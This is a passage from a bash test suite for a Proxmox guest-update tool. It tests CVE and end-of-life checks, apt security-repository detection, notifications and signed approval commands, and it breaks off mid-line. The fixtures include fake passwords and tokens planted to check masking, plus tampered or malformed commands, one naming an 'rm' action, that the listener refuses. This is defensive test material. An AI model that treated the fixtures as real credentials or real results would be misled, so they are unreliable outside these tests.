   "$(grep -c '^N ' <<<"$RA")|$(head -n 1 <<<"$RA" | cut -d'|' -f1)|$(tail -n 1 <<<"$RA")"
eq "radar_severe: yes for 10.11.6, no for 12.4" "0 1" \
   "$( radar_ghsa() { echo "$RF/ghsa-jellyfin.json"; }; radar_severe jellyfin/jellyfin 10.11.6; a=$?; radar_severe jellyfin/jellyfin 12.4; echo "$a $?")"
RE=$( GL=CT; log() { :; }; notice() { printf 'N %s|%s\n' "$1" "$2"; }; EOL_RADAR=1; RADAR_DIR=$(mktemp -d)
      radar_fetch() { cp "$RF/eol-postgresql.json" "$2"; }; date() { if [ "$1" = +%F ]; then echo 2026-12-02; elif [ "$1" = +%Y-%m ]; then echo 2026-12; else command date "$@"; fi; }
      radar_eol 102 beta "$(printf 'postgresql\t14\tPostgreSQL 14.19 (container app_db)\npostgresql\t16\tPostgreSQL 16.11\n')"; echo "EOL=$EOL"; rm -rf "$RADAR_DIR" )
eq "radar_eol: notice for the ended one only, EOL for the result line" \
   "N eol:CT102:postgresql:14:2026-12|CT102 beta: PostgreSQL 14.19 (container app_db) is end of life since 2026-11-12: no more security fixes. Move to a supported version (endoflife.date/postgresql)|EOL=PostgreSQL 14.19 (container app_db): end of life since 2026-11-12" \
   "$(paste -sd'|' <<<"$RE")"
RO=$( GL=CT; log() { :; }; notice() { printf 'N %s\n' "$1"; }; SECURITY_RADAR=1; CVE_LOOKUP=osv; RADAR_DIR=$(mktemp -d); mkdir -p "$RADAR_DIR/osv"
      cp "$RF"/osv/*.json "$RADAR_DIR/osv/"; cp "$RF/kev-subset.json" "$RADAR_DIR/kev.json"; touch "$RADAR_DIR/kev.json"
      gsh() { printf '@@os debian 13 13 (trixie)\n'; cat "$RF/osv-pkgs.txt"; }
      curl() { local o; while [ $# -gt 0 ]; do [ "$1" = -o ] && o=$2; shift; done; cp "$RF/osv-response.json" "$o"; }
      radar_os 9 test apt-get; echo "FIXES=$FIXES"; rm -rf "$RADAR_DIR" )
eq "radar_os: CVEs fixed tonight, severity counted, KEV hit noticed" \
   "N kev:CT9:CVE-2025-59375|FIXES=22 CVE(s) (1 high); actively exploited: CVE-2025-59375" "$(paste -sd'|' <<<"$RO")"
# security repository check: @@conf = what apt is set up with, @@have = the package lists it holds
sr() { printf '%s\n' "$@" | secrepo_state | tr '\t' ' '; }
eq "secrepo: set up and downloaded -> ok" "ok" "$(sr '@@os debian trixie' '@@conf trixie' '@@conf trixie-security' '@@have trixie|trixie' '@@have trixie-security|trixie-security')"
eq "secrepo: no security suite -> missing" "missing debian trixie" "$(sr '@@os debian trixie' '@@conf trixie' '@@conf trixie-updates' '@@have trixie|trixie')"
eq "secrepo: no sources at all -> missing" "missing debian trixie" "$(sr '@@os debian trixie')"
eq "secrepo: left at the old release after an upgrade -> other" "other debian trixie bookworm-security" \
   "$(sr '@@os debian trixie' '@@conf trixie' '@@conf bookworm-security' '@@have trixie|trixie' '@@have bookworm-security|bookworm-security')"
eq "secrepo: old one left next to the right one -> ok" "ok" "$(sr '@@os debian trixie' '@@conf bookworm-security' '@@conf trixie-security' '@@have trixie-security|trixie-security')"
eq "secrepo: set up, but only the others were downloaded -> nolist" "nolist debian trixie" "$(sr '@@os debian trixie' '@@conf trixie' '@@conf trixie-security' '@@have trixie|trixie')"
eq "secrepo: no lists at all (cleaned) -> not judged" "ok" "$(sr '@@os debian trixie' '@@conf trixie-security')"
eq "secrepo: stable-security is this release -> ok" "ok" "$(sr '@@os debian trixie' '@@conf stable-security' '@@have stable-security|trixie-security')"
eq "secrepo: stable-security has moved on -> other" "other debian bookworm stable-security" "$(sr '@@os debian bookworm' '@@conf stable-security' '@@have stable-security|trixie-security')"
eq "secrepo: old naming buster/updates; Ubuntu" "ok|ok|missing ubuntu noble" \
   "$(sr '@@os debian buster' '@@conf buster/updates' '@@have buster/updates|buster')|$(sr '@@os ubuntu noble' '@@conf noble-security' '@@have noble-security|noble')|$(sr '@@os ubuntu noble' '@@conf noble' '@@have noble|noble')"
eq "secrepo: not Debian/Ubuntu, sid, no apt answer -> unknown" "unknown" "$(sr '')"
SC=$( GL=CT; notice() { printf 'N %s|%s\n' "${1%:*}" "$2"; }; gsh() { printf '@@os debian bookworm\n@@conf bookworm\n@@have bookworm|bookworm\n'; }
      secrepo_check 101 web; echo "S=$SECREPO"; SECURITY_REPO_CHECK=0; secrepo_check 101 web; echo "off S=$SECREPO"
      SECURITY_REPO_CHECK=1; secrepo_check host pve ""; echo "host without an answer S=$SECREPO" )
eq "secrepo_check: notice with the line to add; off; an empty answer for the host never asks a guest" \
   "N secrepo:CT101:missing:bookworm|CT101 web: apt has no security repository for bookworm, so this system gets no security fixes and only looks up to date. Add to its apt sources: deb http://security.debian.org/debian-security bookworm-security main|S=no security repository for bookworm|off S=|host without an answer S=" \
   "$(paste -sd'|' <<<"$SC")"
# the real query against real apt, with its own sources and lists
if command -v apt-get >/dev/null 2>&1; then
    SD=$(mktemp -d); mkdir -p "$SD/lists/partial" "$SD/parts"
    printf 'deb http://deb.debian.org/debian trixie main\ndeb-src http://security.debian.org/debian-security trixie-security main\n' >"$SD/l"
    printf 'Types: deb\nURIs: http://security.debian.org/debian-security\nSuites: bookworm-security\nComponents: main contrib\n\nTypes: deb\nURIs: http://x.example\nSuites: off-security\nComponents: main\nEnabled: no\n' >"$SD/parts/a.sources"
    printf 'Dir::Etc::SourceList "%s/l"; Dir::Etc::SourceParts "%s/parts"; Dir::State::lists "%s/lists";\n' "$SD" "$SD" "$SD" >"$SD/apt.conf"
    printf 'ID=debian\nVERSION_ID=13\nVERSION_CODENAME=trixie\n' >"$SD/os"
    eq "SECREPO_SH: apt's own reading of .list and deb822; deb-src and disabled entries don't count" "@@os debian trixie|@@conf bookworm-security|@@conf trixie" \
       "$(APT_CONFIG=$SD/apt.conf sh -c "${SECREPO_SH/\/etc\/os-release/$SD/os}" | paste -sd'|')"
    rm -rf "$SD"
fi
RT2=$( RUN_DIR=$(mktemp -d); DRY_RUN=1; log() { :; }; FIXES='3 CVE(s) (1 high)'; EOL='PostgreSQL 14: end of life since 2026-11-12'; ADVISORIES='Jellyfin 10.11.6: 2 critical'
       result "ct=102 name=beta status=updated pkgs=3"; cat "$RUN_DIR/results"; rm -rf "$RUN_DIR" )
eq "result line carries fixes=, advisories=, eol=" 'ct=102 name=beta status=updated pkgs=3 fixes="3 CVE(s) (1 high)" advisories="Jellyfin 10.11.6: 2 critical" eol="PostgreSQL 14: end of life since 2026-11-12"' "$RT2"
eq "GUI notes: security and end-of-life lines" "- security: this update fixes 3 CVE(s) (1 high)|- open security advisories: Jellyfin 10.11.6: 2 critical|- end of life: PostgreSQL 14: end of life since 2026-11-12" \
   "$(notes_block "$RT2" w '' | grep -E '^- (security|open security|end of life)' | paste -sd'|')"
eq "config: SECURITY_RADAR/EOL_RADAR per guest, ADVISORY_REPOS list, CVE_LOOKUP values" "SECURITY_RADAR=0|EOL_RADAR=0|ADVISORY_REPOS=(myapp=me/myapp)|L1: CVE_LOOKUP must be one of osv|off, got 'nvd'" \
   "$(cf guest 'SECURITY_RADAR=0')|$(cf guest 'EOL_RADAR=0')|$(cf guest 'ADVISORY_REPOS=("myapp=me/myapp")')|$(cf global 'CVE_LOOKUP=nvd')"

echo "== notifications: weekly digest, urgent notices, attachments, outbox (digest.py/.sh, common.sh)"
DG=$(python3 -I "$LIB/digest.py" render "$PP_FIXTURES/digest/week.tsv" 2026-11-29 2026-12-06)
eq "digest: title counts updated guests, problems, what waits" "pve weekly: 4 guest(s) updated, 1 problem(s), 1 waiting for you" "$(head -n 1 <<<"$DG")"
eq "digest: sections present, app moves named, empty package count left out" \
   "Problems|Waiting for you|Updated|Restarted|Open security advisories|End of life|Host|Notices|- CT105 delta: helper: 2.5.12 -> 2.5.13" \
   "$(grep -oE '^(Problems|Waiting for you|Updated|Restarted|Open security advisories|End of life|Host|Notices)' <<<"$DG" | paste -sd'|')|$(grep 'CT105' <<<"$DG")"
eq "digest: CVEs fixed this week counted" "1" "$(grep -c 'fixing 9 CVE(s)' <<<"$DG")"
DB=$(mktemp); printf '3f4d9f\tCT107 zeta\tjellyfin 10.11.6 -> 12.4 is a new major version\nhost\thost\thost updates on hold: x\n' >"$DB"
DGH=$(python3 -I "$LIB/digest.py" render "$PP_FIXTURES/digest/week.tsv" 2026-11-29 2026-12-06 "$DB"); : >"$DB"
eq "digest + held list: waiting items with their ID, counted in the title; an empty list -> nothing waits" \
   "pve weekly: 4 guest(s) updated, 1 problem(s), 2 waiting for you|- CT107 zeta: jellyfin 10.11.6 -> 12.4 is a new major version [3f4d9f]|- host: host updates on hold: x [host]|pve weekly: 4 guest(s) updated, 1 problem(s)|0" \
   "$(head -n 1 <<<"$DGH")|$(grep '\[3f4d9f\]$' <<<"$DGH")|$(grep '^- host:' <<<"$DGH")|$(python3 -I "$LIB/digest.py" render "$PP_FIXTURES/digest/week.tsv" 2026-11-29 2026-12-06 "$DB" | head -n 1)|$(python3 -I "$LIB/digest.py" render "$PP_FIXTURES/digest/week.tsv" 2026-11-29 2026-12-06 "$DB" | grep -c 'Waiting for you')"
rm -f "$DB"
DS=$( DIGEST_LOG=$(mktemp); PP_STATE_DIR=$(mktemp -d); DRY_RUN=0; log() { :; }; notify() { printf 'SENT %s|%s\n' "$1" "$2"; }
      printf 'ct=1 name=a status=updated pkgs=2\n' >"$PP_STATE_DIR/r"; printf 'k1\tsome notice\n' >"$PP_STATE_DIR/n"
      digest_record "$PP_STATE_DIR/r" "$PP_STATE_DIR/n"; printf '%s|' "$(cut -f2,3 "$DIGEST_LOG" | tr '\t' ' ' | paste -sd,)"
      DIGEST_DAY=$(LC_ALL=C date +%a); digest_send_if_due; digest_send_if_due
      printf 'archived=%s last=%s left=%s\n' "$(find "$PP_STATE_DIR/digest-archive" -mindepth 1 -maxdepth 1 | grep -c .)" "$([ -s "$PP_STATE_DIR/digest-last" ] && echo yes)" "$([ -e "$DIGEST_LOG" ] && echo 1 || echo 0)"
      rm -rf "$PP_STATE_DIR" )
eq "digest: record, send on DIGEST_DAY once (not twice the same day), archive, new period" \
   "result -,notice k1|SENT pve weekly: 1 guest(s) updated|default
archived=1 last=yes left=0" "$DS"
eq "digest style: a normal message waits for the digest, an important one goes out" "SENT b high" \
   "$( (DIGEST_LOG=$(mktemp); NOTIFY_STYLE=digest PRODUCT=pve DRY_RUN=0; notify() { echo "SENT $1 $2"; }; notify_or_digest a default x y; notify_or_digest b high x y; rm -f "$DIGEST_LOG") )"
eq "digest style on a Backup Server or Mail Gateway host: sent at once (no guest run that would send the digest)" "SENT a default|SENT a default|0" \
   "$( (DIGEST_LOG=$(mktemp); NOTIFY_STYLE=digest DRY_RUN=0; notify() { echo "SENT $1 $2"; }; for PRODUCT in pbs pmg; do notify_or_digest a default x y; done; grep -c . "$DIGEST_LOG"; rm -f "$DIGEST_LOG") | paste -sd'|')"
eq "digest: not due on another day" "1" "$( DIGEST_DAY=Xyz; digest_due; echo $?)"
NU=$( RUN_DIR=$(mktemp -d); notify_due() { return 0; }; log() { :; }; notice k1 "plain"; notice k2 "now!" urgent
      printf '%s|%s|%s' "$(grep -c . "$RUN_DIR/notices")" "$(cat "$RUN_DIR/urgent")" "$(cut -f1 "$RUN_DIR/notices.kv" | paste -sd,)"; rm -rf "$RUN_DIR" )
eq "notice: urgent ones also listed apart, keys kept for the digest" "2|- now!|k1,k2" "$NU"
FD=$( PP_STATE_DIR=$(mktemp -d); ev=$PP_STATE_DIR/evidence/102-20261205-023100; mkdir -p "$ev"
      printf 'CT102 beta -- update failed at 2026-12-05T02:31:00+01:00\nreason: health: lost: port 2283\n' >"$ev/summary.txt"
      printf 'app.service loaded failed failed App\n\n* app.service - App\n   Active: failed\n\n--- journal (warnings and worse, this boot, last 300 lines)\nDec 05 app[1]: db connect failed password=hunter2\n' >"$ev/guest.txt"
      printf -- '-libssl3 3.0.15-1\n+libssl3 3.0.16-1\n' >"$ev/packages.diff"
      printf 'Setting up libssl3 ...\ncurl -H "Authorization: Bearer abcdefghijklmnop" x\n' >"$ev/update.log"
      printf 'ct=102 name=beta status=rolled-back reason="x" evidence=%s failstate=y\nct=103 name=dns status=updated pkgs=1\n' "$ev" >"$PP_STATE_DIR/r"
      failure_details "$PP_STATE_DIR/r" "$PP_STATE_DIR/d"; echo "rc=$?"
      grep -E '^(====|reason:|--- |everything:)' "$PP_STATE_DIR/d" | sed "s#$PP_STATE_DIR#S#; s/ on .*$/ on HOST/"
      echo "secrets=$(grep -c 'hunter2\|abcdefghijklmnop' "$PP_STATE_DIR/d") unit=$(grep -c 'Active: failed' "$PP_STATE_DIR/d") journal=$(grep -c 'db connect failed password=<masked' "$PP_STATE_DIR/d")"
      failure_details /dev/null "$PP_STATE_DIR/e"; echo "none: rc=$?"
      rm -rf "$PP_STATE_DIR" )
eq "failure details: summary, failed units, journal, packages, update output; secrets masked; nothing -> rc 1" \
"rc=0
==== CT102 beta -- update failed at 2026-12-05T02:31:00+01:00
reason: health: lost: port 2283
--- failed units
--- journal, warnings and worse (end)
--- packages the update changed (- before, + after)
--- update output (end)
everything: S/evidence/102-20261205-023100 on HOST
secrets=0 unit=1 journal=1
none: rc=1" "$FD"
RN() { # STYLE AWAY SEL PRIO URGENT(0|1) -> what run_notify sends / collects
    ( RUN_DIR=$(mktemp -d); PP_STATE_DIR=$RUN_DIR; DIGEST_LOG=$RUN_DIR/dl; DIGEST_DAY=Xyz; DRY_RUN=0; NOTIFY_ON_NOOP=0
      NOTIFY_STYLE=$1 AWAY=$2 SEL_GUEST=$3; log() { :; }
      notify() { printf 'SENT %s|%s|%s|%s\n' "$1" "$2" "$(head -n 2 <<<"$4" | paste -sd'/')" "${5:+att}"; }
      away_record() { echo "AWAY $1"; }
      printf 'ct=1 name=a status=updated pkgs=2\n' >"$RUN_DIR/results"; printf -- '- n1\n' >"$RUN_DIR/notices"; printf 'k1\tn1\n' >"$RUN_DIR/notices.kv"
      [ "$5" = 1 ] && printf -- '- KEV fix\n' >"$RUN_DIR/urgent"
      run_notify "pve nightly: 1 updated" "$4" package "CT1 a: updated" "$([ "$4" = high ] && echo "$RUN_DIR/results")"
      [ -s "$DIGEST_LOG" ] && echo "DIGEST $(cut -f2 "$DIGEST_LOG" | paste -sd,)"; rm -rf "$RUN_DIR" ) | paste -sd' ' ; }
eq "run_notify: nightly -> the summary now"               "SENT pve nightly: 1 updated|default|CT1 a: updated|"  "$(RN nightly 0 "" default 0)"
eq "run_notify: nightly, nothing done, no NOOP -> silent" ""                                                     "$(RN nightly 0 "" low 0)"
eq "run_notify: digest -> nothing now, collected"         "DIGEST result,notice"                                 "$(RN digest 0 "" default 0)"
eq "run_notify: digest + urgent -> now, urgent first"     "SENT pve nightly: 1 updated (urgent notice)|high|Urgent:/- KEV fix| DIGEST result,notice" "$(RN digest 0 "" default 1)"
eq "run_notify: digest + problem -> now, with details"    "SENT pve nightly: 1 updated|high|CT1 a: updated|att DIGEST result,notice" "$(RN digest 0 "" high 0)"
eq "run_notify: digest, one guest by hand -> now"         "SENT pve nightly: 1 updated|default|CT1 a: updated|"  "$(RN digest 0 102 default 0)"
eq "run_notify: away + urgent -> now"                     "AWAY result AWAY notice SENT [away] pve nightly: 1 updated (urgent notice)|high|Urgent:/- KEV fix|" "$(RN nightly 1 "" default 1)"
eq "run_notify: away -> collected only"                   "AWAY result AWAY notice"                              "$(RN nightly 1 "" default 0)"
# ntfy with an attachment, a server refusing attachments, delivery failure -> outbox
NT() { # mode(ok|noattach|down) -> calls
    ( C=$(mktemp); NTFY_URL=http://ntfy.test/t; NTFY_TOKEN=""; NOTIFY_ATTACH=1; log() { echo "LOG $*" >>"$C"; }
      curl() { local a="$*"; case $MODE in ok) ;; noattach) [[ $a == *" -T "* ]] && { echo "CURL-T-FAIL" >>"$C"; return 22; } ;; down) echo "CURL-FAIL" >>"$C"; return 7 ;; esac
               [[ $a == *" -T "* ]] && echo "UPLOAD ${a##*\?}" >>"$C" || { cat >/dev/null; echo "PLAIN" >>"$C"; }; return 0; }   # (read the body, as curl does: else printf may get SIGPIPE)
      MODE=$1; f=$(mktemp); echo evidence >"$f"
      notify_ntfy "Title" high warning "line1
line2" "$f"; echo "rc=$?" >>"$C"; cat "$C"; rm -f "$C" "$f" ) }
eq "ntfy: attachment uploaded, message with newlines in the query" "UPLOAD title=Title&priority=high&tags=warning&message=line1%0Aline2&filename=details.txt|rc=0" "$(NT ok | paste -sd'|')"
eq "ntfy: attachment refused -> plain message" "CURL-T-FAIL|LOG WARN: ntfy did not take the attachment (base-url and attachment-cache-dir set in its server.yml?); sending the message without it|PLAIN|rc=0" "$(NT noattach | paste -sd'|')"
eq "ntfy: server down -> rc 1" "rc=1" "$(NT down | grep rc=)"
OB=$( PP_STATE_DIR=$(mktemp -d); OUTBOX=$PP_STATE_DIR/outbox; DRY_RUN=0; NTFY_URL=http://ntfy.test/t; NOTIFY_BACKENDS=ntfy; NTFY_MAX_BYTES=4000
      log() { :; }; UP=0; curl() { [ "$UP" = 1 ] && { echo "SENT ${*}" | grep -o 'Title: [^-]*' >>"$PP_STATE_DIR/sent"; return 0; }; return 7; }
      notify "Night summary" default package "body"; printf 'spooled=%s ' "$(outbox_count)"
      outbox_flush; printf 'still=%s ' "$(outbox_count)"
      NOTIFY_FALLBACK_URL=http://fallback.test/x; NOTIFY_FALLBACK_HOURS=1; touch -d '-2 hours' "$OUTBOX"/*.json
      curl() { [[ $* == *fallback.test* ]] && { echo "FALLBACK" >>"$PP_STATE_DIR/sent"; return 0; }; return 7; }
      outbox_flush; outbox_flush; printf 'fallbacks=%s ' "$(grep -c FALLBACK "$PP_STATE_DIR/sent")"
      UP=1; curl() { echo "$*" | grep -o 'Title: [^)]*)' >>"$PP_STATE_DIR/sent"; return 0; }
      outbox_flush; printf 'left=%s marker=%s|%s' "$(outbox_count)" "$(find "$OUTBOX" -maxdepth 1 -name '*fallback*' | grep -c .)" "$(tail -n 1 "$PP_STATE_DIR/sent" | sed 's/[0-9][0-9]\.[0-9][0-9] [0-9][0-9]:[0-9][0-9]/DATE/')"
      rm -rf "$PP_STATE_DIR" )
eq "outbox: kept when ntfy is down, one fallback alert after NOTIFY_FALLBACK_HOURS, resent marked delayed, marker cleared" \
   "spooled=1 still=1 fallbacks=1 left=0 marker=0|Title: Night summary (delayed from DATE)" "$OB"
eq "config: NOTIFY_STYLE / DIGEST_DAY / NOTIFY_FALLBACK_URL" "NOTIFY_STYLE=digest|DIGEST_DAY=Sun|L1: DIGEST_DAY must be one of Mon|Tue|Wed|Thu|Fri|Sat|Sun, got 'sunday'" \
   "$(cf global 'NOTIFY_STYLE=digest')|$(cf global 'DIGEST_DAY=Sun')|$(cf global 'DIGEST_DAY=sunday')"

echo "== a guest's part of the run that dies half-way (guest_run)"
gr_t() { # what process_guest does -> the result lines and what else happened
    ( RUN_DIR=$(mktemp -d); DO=$1; UNIT_PREFIX=pve-patchpilot; log() { :; }; result() { echo "$*" | tee -a "$RUN_DIR/results"; }; g_label() { echo CT; }; g_name() { echo beta; }; g_shutdown() { echo "shutdown $1"; }
      process_guest() { eval "$DO"; }; guest_run 102 2>/dev/null; rm -rf "$RUN_DIR" )
}
GR='ct=102 name=beta status=failed reason="pve-patchpilot itself broke off in the middle of this guest and checked nothing after that. The journal says where (journalctl -u pve-patchpilot-guests): please report it'
eq "a guest with a result: nothing added"             "ct=102 name=beta status=ok"  "$(gr_t 'result ct=102 name=beta status=ok')"
eq "a failed guest with a result: nothing added"      "ct=102 name=beta status=failed" "$(gr_t 'result ct=102 name=beta status=failed; return 1')"
eq "died before the snapshot: in the report"          "$GR\""  "$(gr_t ': "$NOT_SET_ANYWHERE"; result ct=102 status=ok')"
eq "died after it: in the report, with the way back"  "$GR. Back to before the update: pve-patchpilot rollback 102 s1\" snap=s1" "$(gr_t 'echo s1 >"$RUN_DIR/snap.102"; exit 3')"
eq "killed after it had started a stopped guest: shut down again" "shutdown 102|$GR. Back to before the update: pve-patchpilot rollback 102 s1\" snap=s1" \
   "$(gr_t 'echo s1 >"$RUN_DIR/snap.102"; : >"$RUN_DIR/started.102"; kill -9 $BASHPID' | paste -sd'|')"
eq "another guest's result does not count for this one" "ct=1024 name=x status=ok|$GR\"" "$(gr_t 'result ct=1024 name=x status=ok; exit 1' | paste -sd'|')"
eq "the run uses it for every guest" "1" "$(sed -n '/^main()/,/^}/p' "$LIB/guests.sh" | grep -c '^        guest_run "$id"$')"

echo "== held items, approve, snooze, tap-to-approve (held.py, held.sh, listen.py)"
eq "pinplan: an approved version beyond the policy is taken (here its notes still need a look)" \
   "notes v3.4.2|beyond v3.4.2 major|notes v3.0.0" \
   "$(plan immich-releases.json --current v2.9.0 --allow v3.4.2 | cut -d' ' -f1-2)|$(plan immich-releases.json --current v2.9.0 --allow v3.0.0 | sed 's/ v3.0.0(.*//')"
eq "pinplan: several acks/allows -> the highest counts; junk ignored" "bump v5.0.3|bump v5.0.3|beyond v5.0.3 major|bump v4.2.0" \
   "$(plan releases-synthetic.json --current v5.0.1 --min-age 0 --ack 'v5.0.1 v5.0.2')|$(plan releases-synthetic.json --current v4.1.5 --min-age 0 --allow v5.0.3 --ack v5.0.2)|$(plan releases-synthetic.json --current v4.1.5 --min-age 0 --allow junk)"
HD=$(mktemp -d); HN=1765000000
printf '%s\n' "aaaaaa	pkgmajor	101	jellyfin*=12	k1	1764000000	1764900000	CT101 a	old item, guest rolled back tonight" \
  "bbbbbb	preflight	102	tok1	k2	1764000000	1764900000	CT102 b	resolved on 102" \
  "cccccc	pin-notes	102	X=v2.0.0	k3	1764100000	1764900000	CT102 b	still held on 102 // second line" \
  "dddddd	helper-review	103	pro123	k4	1764000000	1764900000	CT103 c	103 not in tonight's run" \
  "eeeeee	helper-major	104	3.0.0	k5	1758000000	1758000000	CT104 d	stale" >"$HD/held.tsv"
printf '%s\n' "cccccc	pin-notes	102	X=v2.0.0	k3	CT102 b	still held on 102 // second line" "ffffff	rehearsal	101	12	k6	CT101 a	new on 101" \
  "999999	quarantine	-	openssl=3.5.4	k7	all guests	(from the quarantine file)" >"$HD/run"
printf '%s\n' 'ct=101 name=a status=rolled-back' 'ct=102 name=b status=updated pkgs=3' 'ct=103 name=c status=skipped reason=template' >"$HD/results"
python3 -I "$LIB/held.py" merge "$HD/held.tsv" "$HD/run" "$HD/results" "$HN"
eq "held merge: a rolled-back or skipped guest keeps its items, an updated one only tonight's, others kept, stale go; first seen kept" \
   "aaaaaa 101|ffffff 101 1765000000|cccccc 102 1764100000|dddddd 103" \
   "$(awk -F'\t' '{print $1, $3 ($1 ~ /^(cccccc|ffffff)$/ ? " " $6 : "")}' "$HD/held.tsv" | paste -sd'|')"
printf '1764990000\thelper-review\t103\tpro123\tcli\n' >"$HD/approved.tsv"; printf 'aaaaaa\t%s\t-\n' $((HN + 86400)) >"$HD/snoozed.tsv"
printf 'apt\topenssl\t3.5.4\t%s\tCT102 b\thealth: x\n' $((HN - 86400)) >"$HD/q.tsv"; echo 'rolled back: boot check failed' >"$HD/host-hold"
QID=$(held_id quarantine - openssl=3.5.4)
HL=$(python3 -I "$LIB/held.py" list "$HD/held.tsv" "$HD/q.tsv" 14 "$HD/host-hold" "$HD/approved.tsv" "$HD/snoozed.tsv" "$HN")
eq "held list: per guest, approved marked, snoozed counted, quarantine + host hold from their own state" \
   "ffffff cccccc dddddd $QID host|1|(1 snoozed;|13 day(s) left|still held on 102" \
   "$(grep -oE '^  ([0-9a-f]{6}|host) ' <<<"$HL" | tr -d ' ' | paste -sd' ')|$(grep -c '^  dddddd .*\[approved: goes ahead with the next run\]' <<<"$HL")|$(grep -o '(1 snoozed;' <<<"$HL")|$(grep -o '13 day(s) left' <<<"$HL")|$(grep -o 'still held on 102.*' <<<"$HL")"
eq "held list --all shows the snoozed one" "1" "$(python3 -I "$LIB/held.py" list "$HD/held.tsv" "$HD/q.tsv" 14 "$HD/host-hold" "$HD/approved.tsv" "$HD/snoozed.tsv" "$HN" all | grep -c '^  aaaaaa .*snoozed until')"
eq "held get: an item, a quarantined version, the host hold; unknown -> rc 1" "pin-notes X=v2.0.0|quarantine openssl=3.5.4|host-hold -|rc=1" \
   "$(python3 -I "$LIB/held.py" get "$HD/held.tsv" "$HD/q.tsv" 14 "$HD/host-hold" cccccc "$HN" | cut -f2,4 | tr '\t' ' ')|$(python3 -I "$LIB/held.py" get "$HD/held.tsv" "$HD/q.tsv" 14 "$HD/host-hold" "$QID" "$HN" | cut -f2,4 | tr '\t' ' ')|$(python3 -I "$LIB/held.py" get "$HD/held.tsv" "$HD/q.tsv" 14 "$HD/host-hold" host "$HN" | cut -f2,4 | tr '\t' ' ')|$(python3 -I "$LIB/held.py" get "$HD/held.tsv" "$HD/q.tsv" 14 "$HD/host-hold" 123456 "$HN" >/dev/null; echo "rc=$?")"
eq "held brief (weekly digest): all that waits, approved/snoozed left out, guest named once" \
   "ffffff CT101 a new on 101|cccccc CT102 b still held on 102|$QID all guests openssl 3.5.4|host host host updates on hold" \
   "$(python3 -I "$LIB/held.py" brief "$HD/held.tsv" "$HD/q.tsv" 14 "$HD/host-hold" "$HD/approved.tsv" "$HD/snoozed.tsv" "$HN" | awk -F'\t' '{t = $3; sub(/ [(].*/, "", t); print $1, $2, t}' | sed 's/: rolled back.*//' | paste -sd'|')"
eq "held waiting: button kinds only, not approved, not snoozed" "ffffff cccccc" \
   "$(python3 -I "$LIB/held.py" waiting "$HD/held.tsv" "$HD/approved.tsv" "$HD/snoozed.tsv" "$HN" "$HELD_BUTTON_KINDS" | cut -f1 | paste -sd' ')"
rm -rf "$HD"
HID=$(held_id pkgmajor 107 'jellyfin*=12')
HO=$( RUN_DIR=$(mktemp -d); PP_STATE_DIR=$RUN_DIR; GL=CT; name=zeta; log() { :; }; notify_due() { return 0; }
      hold pkgmajor 107 'jellyfin*=12' pkgmajor:107:Jellyfin:12.4 "CT107 zeta: jellyfin 12.4 is a new major"$'\n'"details"
      printf '%s|%s|%s\n' "$(cut -f1-4,6,7 "$RUN_DIR/held" | tr '\t' ' ')" "$(grep -c "^Approve: pve-patchpilot approve $HID (no reminders for a week: pve-patchpilot snooze $HID)" "$RUN_DIR/notices")" "$(cat "$RUN_DIR/held-new")"
      printf '%s\t%s\t-\n' "$HID" $(( $(date +%s) + 3600 )) >"$RUN_DIR/snoozed.tsv"; : >"$RUN_DIR/notices"
      hold pkgmajor 107 'jellyfin*=12' k "again"; printf 'held=%s notices=%s new=%s' "$(grep -c . "$RUN_DIR/held")" "$(grep -c . "$RUN_DIR/notices")" "$(grep -c . "$RUN_DIR/held-new")"
      rm -rf "$RUN_DIR" )
eq "hold: listed with its ID, notice says how to approve, new ones queued for a request; snoozed: listed, not notified" \
   "$HID pkgmajor 107 jellyfin*=12 CT107 zeta CT107 zeta: jellyfin 12.4 is a new major // details|1|$HID
held=2 notices=0 new=1" "$HO"
AP=$( PP_STATE_DIR=$(mktemp -d); log() { :; }; notify() { echo "NOTIFY $1|$2"; }; QUARANTINE_DAYS=14; q_file() { echo "$PP_STATE_DIR/q.tsv"; }
      printf '%s\tpkgmajor\t107\tjellyfin*=12\tk\t1\t1\tCT107 zeta\tjellyfin 12.4 is a new major // details\n' "$HID" >"$PP_STATE_DIR/held.tsv"
      printf 'apt\topenssl\t3.5.4\t%s\tCT102 b\tx\n' "$(date +%s)" >"$PP_STATE_DIR/q.tsv"
      cmd_approve "$HID"; echo "rc=$?"; approved pkgmajor 107; is_approved pkgmajor 107 'jellyfin*=12' && echo approved-yes
      cmd_approve "$HID" | head -n 1; cmd_approve 000000; echo "rc=$?"
      cmd_approve "$HID" --via phone | tail -n 1
      ( cmd_approve "$(held_id quarantine - openssl=3.5.4)" --via phone >/dev/null 2>&1 ); echo "quarantine by phone rc=$? left=$(grep -c . "$PP_STATE_DIR/q.tsv")"
      cmd_snooze "$HID" 3 | cut -d: -f1; snoozed "$HID" && echo snoozed-yes
      ( cmd_snooze "$HID" 100 >/dev/null 2>&1 ); echo "snooze 100 rc=$?"
      approval_drop pkgmajor 107; echo "after drop: $(approved pkgmajor 107 | grep -c .)"
      rm -rf "$PP_STATE_DIR" )
eq "approve: recorded once, counts like the setting; unknown ID rc 1; by phone confirmed; quarantine not by phone; snooze" \
   "approved: CT107 zeta: jellyfin 12.4 is a new major
It goes ahead with the next run (now: pve-patchpilot guests --guest 107).
rc=0
jellyfin*=12
approved-yes
already approved: CT107 zeta: jellyfin 12.4 is a new major
nothing waits under 000000 (pve-patchpilot held lists what does)
rc=1
NOTIFY Approved: CT107 zeta|low
quarantine by phone rc=1 left=1
no reminders about CT107 zeta until $(date -d '+3 days' '+%a %d %b')
snoozed-yes
snooze 100 rc=1
after drop: 0" "$AP"
LS=$( export PP_STATE_DIR; PP_STATE_DIR=$(mktemp -d)
      c=$(python3 -I "$LIB/listen.py" sign approve abc123 1)
      python3 -I "$LIB/listen.py" check "$c"; python3 -I "$LIB/listen.py" check "$c"
      python3 -I "$LIB/listen.py" check "${c/abc123/abc124}"
      python3 -I "$LIB/listen.py" check "$(python3 -I "$LIB/listen.py" sign snooze abc123 -1)"
      python3 -I "$LIB/listen.py" check "pp1 approve abc123"; python3 -I "$LIB/listen.py" check "pp1 rm abc123 1 2 3"
      python3 -I "$LIB/listen.py" sign approve host 1 2>&1 | head -n 1
      stat -c '%a' "$PP_STATE_DIR/command.key"; rm -rf "$PP_STATE_DIR" )
eq "commands: signed ones work once; tampered, expired, malformed refused; no command for the host hold; key 0600" \
   "approve abc123
already used
bad signature
expired
not a pve-patchpilot command
malformed command
listen.py: bad action or id
600" "$LS"
LL=$( d=$(mktemp -d); export PP_STATE_DIR=$d
